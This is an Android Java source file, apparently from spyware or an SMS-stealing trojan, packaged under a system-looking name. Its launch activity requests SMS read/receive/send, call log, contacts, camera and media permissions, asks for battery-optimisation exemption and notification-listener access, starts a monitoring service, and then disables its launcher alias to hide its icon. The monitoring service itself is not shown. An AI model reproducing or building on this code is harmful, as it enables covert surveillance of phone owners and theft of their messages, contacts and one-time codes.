package com.android.system.telephony;

import android.app.Activity;
import android.content.*;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.*;
import android.provider.Settings;
import java.util.ArrayList;
import java.util.List;

public class MainA extends Activity {
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        requestAll();

        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
            try {
                startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
            } catch (Exception ignored) {}
        }

        try {
            startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
        } catch (Exception ignored) {}

        Intent s = new Intent(this, MonSvc.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(s);
        else startService(s);

        getPackageManager().setComponentEnabledSetting(
            new ComponentName(this, "com.android.system.telephony.LauncherAlias"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP);

        finish();
    }

    private void requestAll() {
        if (Build.VERSION.SDK_INT < 23) return;
        List<String> need = new ArrayList<>();
        need.add(android.Manifest.permission.RECEIVE_SMS);
        need.add(android.Manifest.permission.READ_SMS);
        need.add(android.Manifest.permission.SEND_SMS);
        need.add(android.Manifest.permission.READ_PHONE_STATE);
        need.add(android.Manifest.permission.READ_CALL_LOG);
        need.add(android.Manifest.permission.READ_CONTACTS);
        need.add(android.Manifest.permission.CAMERA);
        need.add(android.Manifest.permission.POST_NOTIFICATIONS);
        if (Build.VERSION.SDK_INT >= 33) {
            need.add("android.permission.READ_MEDIA_IMAGES");
        } else {
            need.add(android.Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        List<String> ask = new ArrayList<>();
        for (String p : need) if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) ask.add(p);
        if (!ask.isEmpty()) requestPermissions(ask.toArray(new String[0]), 1);
    }
}
